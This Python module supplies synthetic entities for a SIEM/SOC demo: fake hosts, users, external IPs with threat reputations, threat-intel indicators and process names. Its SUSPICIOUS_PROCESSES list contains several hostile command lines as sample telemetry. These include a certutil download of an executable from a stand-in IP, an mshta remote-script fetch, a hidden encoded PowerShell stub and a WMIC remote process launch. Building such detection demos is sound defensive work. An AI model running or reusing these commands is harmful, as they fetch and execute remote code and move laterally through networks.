"""
Shared entity pool for the siem-soc demo.

The three generators, inject_attack.py, and hbase/seed_hbase.py all draw from
these lists so entity references line up across the pipeline. If the agent
looks up 'srv-web-01' in HBase, that host must also be a plausible target in
the endpoint stream and a plausible dst_ip in the firewall stream.

Small enough to reason about, large enough to feel realistic. All entities
are synthetic — no real IPs, hostnames, users, or hashes.
"""

from __future__ import annotations

# --- Internal assets --------------------------------------------------------
# hostname → (internal_ip, criticality, os_family, owner_team)
INTERNAL_ASSETS = [
    ("srv-web-01",   "10.0.1.15",  "HIGH",     "linux",   "infrastructure"),
    ("srv-web-02",   "10.0.1.16",  "HIGH",     "linux",   "infrastructure"),
    ("srv-db-prod",  "10.0.2.10",  "CRITICAL", "linux",   "data-platform"),
    ("srv-db-01",    "10.0.2.11",  "HIGH",     "linux",   "data-platform"),
    ("srv-ad-01",    "10.0.3.10",  "CRITICAL", "windows", "identity"),
    ("srv-ad-02",    "10.0.3.11",  "CRITICAL", "windows", "identity"),
    ("srv-fs-01",    "10.0.4.20",  "HIGH",     "windows", "collaboration"),
    ("srv-fs-02",    "10.0.4.21",  "MEDIUM",   "windows", "collaboration"),
    ("srv-jump-01",  "10.0.0.5",   "HIGH",     "linux",   "infrastructure"),
    ("srv-mail-01",  "10.0.5.10",  "HIGH",     "linux",   "collaboration"),
    ("wks-admin-01", "10.0.10.51", "MEDIUM",   "windows", "it-ops"),
    ("wks-admin-02", "10.0.10.52", "MEDIUM",   "windows", "it-ops"),
    ("wks-dev-01",   "10.0.10.101","LOW",      "linux",   "engineering"),
    ("wks-dev-02",   "10.0.10.102","LOW",      "linux",   "engineering"),
    ("wks-hr-01",    "10.0.10.201","MEDIUM",   "windows", "hr"),
    ("wks-finance-01","10.0.10.211","HIGH",    "windows", "finance"),
    ("wks-clinical-01","10.0.10.221","HIGH",   "windows", "clinical"),
    ("app-eligibility","10.0.20.10","HIGH",    "linux",   "programs"),
    ("app-claims-01","10.0.20.20", "HIGH",     "linux",   "programs"),
    ("app-portal-01","10.0.20.30", "HIGH",     "linux",   "programs"),
]

INTERNAL_HOSTS = [row[0] for row in INTERNAL_ASSETS]
INTERNAL_IPS = [row[1] for row in INTERNAL_ASSETS]

# --- Identities -------------------------------------------------------------
# user_id → (department, privilege_level, employment_status)
IDENTITIES = [
    ("jsmith",       "hr",             "standard",    "active"),
    ("mchen",        "engineering",    "standard",    "active"),
    ("rgarcia",      "engineering",    "standard",    "active"),
    ("tanderson",    "finance",        "standard",    "active"),
    ("kobrien",      "clinical",       "standard",    "active"),
    ("pjohnson",     "programs",       "standard",    "active"),
    ("dwilliams",    "it-ops",         "elevated",    "active"),
    ("aparker",      "it-ops",         "elevated",    "active"),
    ("nrivera",      "identity",       "admin",       "active"),
    ("skim",         "identity",       "admin",       "active"),
    ("bwallace",     "data-platform",  "admin",       "active"),
    ("jharris",      "infrastructure", "admin",       "active"),
    ("root",         "infrastructure", "admin",       "active"),      # break-glass
    ("administrator","identity",       "admin",       "active"),      # windows AD
    ("svc_backup",   "infrastructure", "service",     "active"),
    ("svc_deploy",   "engineering",    "service",     "active"),
    ("svc_scan",     "it-ops",         "service",     "active"),
    ("svc_sql",      "data-platform",  "service",     "active"),
    ("contractor01", "engineering",    "standard",    "expiring"),
    ("intern01",     "programs",       "standard",    "active"),
]

USER_IDS = [row[0] for row in IDENTITIES]
# Service accounts are the ones an attacker preferentially targets — the agent
# should be able to weight these in its narrative.
SERVICE_ACCOUNTS = [u for u, _, priv, _ in IDENTITIES if priv == "service"]
ADMIN_ACCOUNTS = [u for u, _, priv, _ in IDENTITIES if priv == "admin"]

# --- External IPs and geolocations ------------------------------------------
# (ip, country_code, lat, lon, threat_reputation)
# threat_reputation: "clean" | "suspicious" | "malicious"
# The generator will mostly use clean IPs; inject_attack.py picks the malicious
# one for the wow moment.
EXTERNAL_IPS = [
    # Attacker anchor for the demo scenario (used by inject_attack.py)
    ("203.0.113.42",  "RU",  55.7558,  37.6173,  "malicious"),
    # Known-bad and suspicious peers (populate the map with a couple of red dots
    # during background traffic to make the demo feel alive)
    ("198.51.100.7",  "CN",  39.9042, 116.4074,  "suspicious"),
    ("198.51.100.99", "KP",  39.0392, 125.7625,  "malicious"),
    ("192.0.2.66",    "IR",  35.6892,  51.3890,  "suspicious"),
    # Clean traffic — customers, remote workers, SaaS callbacks
    ("52.94.10.15",   "US",  47.6062,-122.3321,  "clean"),
    ("13.107.42.14",  "US",  37.7749,-122.4194,  "clean"),
    ("104.16.132.229","US",  38.9072, -77.0369,  "clean"),
    ("142.250.80.46", "US",  33.4484,-112.0740,  "clean"),
    ("151.101.1.140", "GB",  51.5074,  -0.1278,  "clean"),
    ("52.219.100.60", "DE",  52.5200,  13.4050,  "clean"),
    ("35.190.10.10",  "SG",   1.3521, 103.8198,  "clean"),
    ("104.244.42.65", "US",  40.7128, -74.0060,  "clean"),
    ("172.217.16.14", "US",  32.7767, -96.7970,  "clean"),
    ("54.239.28.85",  "CA",  43.6532, -79.3832,  "clean"),
    ("140.82.121.4",  "US",  47.6062,-122.3321,  "clean"),
]
EXTERNAL_CLEAN_IPS = [row for row in EXTERNAL_IPS if row[4] == "clean"]
EXTERNAL_MALICIOUS_IPS = [row for row in EXTERNAL_IPS if row[4] == "malicious"]

# --- Threat intel indicators (populated into HBase) -------------------------
# ioc → (ioc_type, source, confidence)
THREAT_INTEL = [
    # IPs
    ("203.0.113.42",  "ip",     "state-fusion-center", "HIGH"),
    ("198.51.100.99", "ip",     "cisa-aa26",           "HIGH"),
    ("198.51.100.7",  "ip",     "commercial-feed",     "MEDIUM"),
    ("192.0.2.66",    "ip",     "internal-honeypot",   "MEDIUM"),
    # Hashes (fake SHA-256s that inject_attack.py will emit)
    ("a1b2c3d4e5f6" + "0" * 52,  "hash", "state-fusion-center", "HIGH"),
    ("deadbeef" * 8,             "hash", "cisa-aa26",           "HIGH"),
    # Domains
    ("evil-c2.example",          "domain", "commercial-feed", "HIGH"),
    ("phish-payroll.example",    "domain", "state-fusion-center", "MEDIUM"),
    # File paths (living-off-the-land indicators)
    ("C:\\Windows\\Temp\\update.ps1", "path", "internal-huntteam", "MEDIUM"),
]

# --- Ports and processes for realism ----------------------------------------
COMMON_PORTS = [22, 80, 443, 3389, 445, 3306, 5432, 8080, 8443, 25, 53, 993]
INTERNAL_PORTS = [22, 3389, 445, 5985, 5986]   # SSH, RDP, SMB, WinRM

BENIGN_PROCESSES = [
    "sshd", "nginx", "postgres", "python3", "node", "java", "explorer.exe",
    "chrome.exe", "outlook.exe", "svchost.exe", "System", "backup-agent",
    "cron", "systemd", "dbus-daemon", "cloudera-monitor", "prom-node-exp",
]

SUSPICIOUS_PROCESSES = [
    ("powershell.exe", "powershell -NoP -W Hidden -EncodedCommand SQBFAFgAI..."),
    ("cmd.exe",        "cmd /c certutil -urlcache -f http://192.0.2.66/tools.exe %TEMP%\\t.exe"),
    ("mshta.exe",      "mshta.exe javascript:a=GetObject('script:http://198.51.100.7/x')"),
    ("rundll32.exe",   "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \""),
    ("wmic.exe",       "wmic /node:10.0.2.10 process call create cmd.exe"),
]
